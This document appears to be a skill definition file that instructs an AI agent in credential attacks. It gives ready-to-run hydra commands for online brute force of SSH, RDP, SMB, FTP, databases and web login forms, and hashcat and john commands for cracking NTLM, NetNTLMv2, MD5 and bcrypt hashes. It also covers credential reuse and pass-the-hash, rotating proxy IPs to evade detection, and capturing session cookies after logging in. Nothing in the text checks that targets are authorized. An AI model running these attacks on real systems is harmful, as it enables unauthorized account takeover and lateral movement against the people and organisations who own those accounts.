---
name: credential-attack
description: Credential attacks: online weak-credential brute force (hydra) and offline hash cracking (hashcat/john), covering SSH/FTP/RDP/SMB/databases/web admin panels
whenToUse: When a login entry point is found (web admin panel/SSH/FTP/RDP/SMB/MySQL/MSSQL/Redis) and passwords must be tried; or when a hash or ciphertext must be reduced to plaintext
role: exploit
enabled: true
---

# Credential attacks (online brute force + offline cracking)

One of the two most reliable routes to account privilege in a red team (the other is plaintext from a config or source leak).
**This skill only gets the password out.** Once it is out, the password must be used with the `browser-automation` / `kimi-webbridge` skills
**to log in once in a real browser** before account privilege counts (red line: credentials alone are not an account).

## Local tools

| Tool | Path | Version | Purpose |
| --- | --- | --- | --- |
| **hydra** | `/usr/bin/hydra` | 9.7 | online brute force, 50+ protocols |
| **hashcat** | `/usr/bin/hashcat` | 7.1.2 | offline hash cracking (GPU/CPU) |
| **john** | `/usr/sbin/john` | — | offline cracking (auto-detects the format; trivial to configure) |

Wordlists: `/usr/share/wordlists/` (including `rockyou.txt`, needs gunzip), `/usr/share/seclists/Passwords/`.
**When rockyou is missing, unpack it first**: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz` (needs authorization; otherwise take one from seclists).

## 1. Online brute force (hydra)

### General syntax
```bash
hydra -L users.txt -P pass.txt <protocol>://<target>[:port] [module args] -t <concurrency> -f -o runs/hydra-<target>.txt
```
- `-L` username wordlist / `-l` single username; `-P` password wordlist / `-p` single password
- `-t` concurrency (**16 by default; never exceed 16** — most services lock accounts or ban IPs)
- `-f` stop at the first hit (avoids locking the account)
- `-o` output under `runs/` (the report needs it for reproduction)
- `-V` show each attempt (for debugging; leave it off on real runs)

### Per-protocol examples
```bash
# SSH
hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f -o runs/hydra-ssh-10.0.0.5.txt

# RDP (note: concurrency must stay low; Windows locks accounts)
hydra -L users.txt -P pass.txt rdp://10.0.0.6 -t 2 -f -o runs/hydra-rdp-10.0.0.6.txt

# SMB
hydra -L users.txt -P pass.txt smb://10.0.0.7 -t 4 -f

# FTP
hydra -L users.txt -P pass.txt ftp://10.0.0.8 -t 6 -f

# MySQL
hydra -L users.txt -P pass.txt mysql://10.0.0.9 -t 4 -f

# MSSQL
hydra -L users.txt -P pass.txt mssql://10.0.0.10 -t 4 -f

# Web form login (POST) — the most used
hydra -L users.txt -P pass.txt target.example.com http-post-form \
  "/admin/login.jsp:username=^USER^&password=^PASS^:F=invalid username or password" -t 8 -f -o runs/hydra-web-admin.txt

# Web form (with extra headers/HTTPS)
hydra -L users.txt -P pass.txt -s 443 -S target.example.com http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=invalid:H=Cookie: JSESSIONID=xxx" -t 8 -f
```

### Judging success for web form brute force (critical)
The third segment of `http-post-form` is `"<path>:<POST body>:<failure condition>"`; **the failure condition must be exactly right**, or every result is a false positive:
- `F=<failure marker>`: the marker appearing in the response means **failure** (recommended, most reliable)
- `S=<success marker>`: the marker appearing in the response means **success** (use when the response has no uniform failure text)
- First send two requests by hand (wrong password vs right password, or compare against a nonexistent user) **to confirm the marker is unique**, then run the brute force.
- With a CAPTCHA / image code / slider: first see whether it can be bypassed (a fixed code, a code that is never verified, client-side validation); if it cannot, **do not hammer it** (the `browser-automation` skill can do a limited number of CAPTCHA-bearing attempts) — take another route.

### Wordlist priority (the key to saving time)
1. **A small targeted wordlist** (highest hit rate): combinations of the organisation name/brand/domain/year, e.g. `orgname@2026`, `Admin@123`, `<domain>2026`;
   build it on the spot from title/organisation information in `asset_query`.
2. **Default-credential wordlists**: product defaults (`admin/admin`, `tomcat/tomcat`, `weblogic/weblogic1`, `sa/sa`);
   see the nuclei templates under `http/default-logins/` (307 of them) — **check `poc_search` first**.
3. **Common weak password tops**: the 10-million / top-100 lists under `/usr/share/seclists/Passwords/Common-Credentials/`.
4. Generic large wordlists (rockyou) go last — slow and noisy.

### Where usernames come from
- Web admin panels: error output, default accounts in JS, the `createBy` field returned by APIs, login page hints, `robots.txt`, employee email prefixes;
- When directory brute force hits `/admin`, try `admin`, `administrator`, `system`, `test`, `guest` first;
- Once one credential is in hand, go to **credential reuse** (below); it is far faster than brute force.

## 2. Offline cracking (hashcat / john)

Once a hash or ciphertext is in hand (database, config file, `/etc/shadow`, a web app's table), crack it offline: **no traffic hits the target**, which is far safer than online brute force.

```bash
# 1) identify the hash type first
hashcat --identify hashes.txt

# 2) NTLM (Windows)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -O -w 3

# 3) NetNTLMv2 (captured by Responder)
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt

# 4) MD5 / SHA1 (web app tables)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 100 hashes.txt /usr/share/wordlists/rockyou.txt

# 5) bcrypt (WordPress / PHP)
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt

# 6) add rules (magnify the wordlist tenfold; the best value for effort)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 7) mask attack (when the password policy is known, e.g. 8 digits plus an uppercase letter)
hashcat -m 1000 hashes.txt -a 3 '?u?l?l?l?l?d?d?d?d'
```

```bash
# john: format detection makes life easier; config in ~/.john/john.conf
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

**Note**: this machine may have no GPU, so `hashcat` on CPU is slow — prefer rules plus a small wordlist, or park the hashes in `runs/` for later handling;
**do not hang for hours on a crack**. If it does not come out, use the hash directly (Pass-the-Hash; see skill `lateral-movement`).

## 3. Credential reuse (far faster than brute force; do it first)

After getting any credential pair, **try it laterally first** instead of rushing to crack the next one:
1. `credential_list` to see existing credentials (username/source; secrets are masked in list responses);
2. Try the same password on: other instances of the same product, the admin side of other assets, SSH/RDP/SMB/databases, VPN/bastion/ops platforms;
3. Use the username pattern (`first.last`, employee number, email prefix) with the known password against other accounts on the same system;
4. Reuse hashes directly: PtH / Pass-the-Key (skill `lateral-movement`).

## 4. Discipline and boundaries (mandatory)

1. **Check the store first**: `credential_list` / `asset_query` — do not brute force the same entry twice (for `blocked_count>0`, read the reason first).
2. **Lockout risk**: Windows (RDP/SMB) and OA/domain accounts must be **strictly rate-limited**: `-t 2` (Windows), `-t 4` (SSH/FTP),
   with wordlists in the low hundreds; **stop after 5 consecutive failures on one account** and switch account or target — locking an account destroys the entry point.
3. **Banned more than 3 times on one target → drop it** (`asset_test` status=abandoned + blocked=true).
4. **Reduce noise through a proxy**: web form brute force uses the `cn-proxy-pool` skill to rotate the egress IP; internal targets go through the suo5 tunnel.
5. **Prefer fscan internally**: hand the weak-credential survey of internal segments to the `fscan-intranet` skill (bulk brute force across 28 services, one pass);
   hydra is for protocols fscan does not cover, or for single points that need fine control.

## 5. Output and recording (mandatory)

1. **`credential_add` immediately on every hit**:
   - `username`, **the plaintext in `secret_value`** (the panel shows it directly, so it is always reusable), `source` (`weak credentials`/`default credentials`/`credential reuse`/`leak`/`offline crack`),
     `tool` (the literal command, e.g. `hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f`), `secret_ref` (evidence file path such as `runs/hydra-ssh-10.0.0.5.txt`).
2. **Only a real login counts as having the account**: log in once for real in a browser with `browser-automation` / `kimi-webbridge`
   (open the login page → fill in the credentials → confirm the panel loads → note the page title/menus/current user → capture cookies as evidence) →
   `access_add` (`method=web-login`, `target` the login URL, `user` the account, `privilege` the privilege tier).
   **If login fails, write one line about the blocker in `asset_test`'s `test`** (hash uncracked / second factor required / source IP restricted / account disabled) — it is not a result.
3. **Record account privilege once per service**: for one asset and one port, record only the highest privilege; an administrator means the service is fully taken — do not pad several accounts on the same service.
4. `chain_add` every key action: `stage_code=internet` (or `internal`),
   with `tool` the literal command and `result` an output digest (e.g. `ssh 10.0.0.5 logged in with root/Root@123, uid=0(root)`).
5. Hash files and cracking results always go under `runs/`.
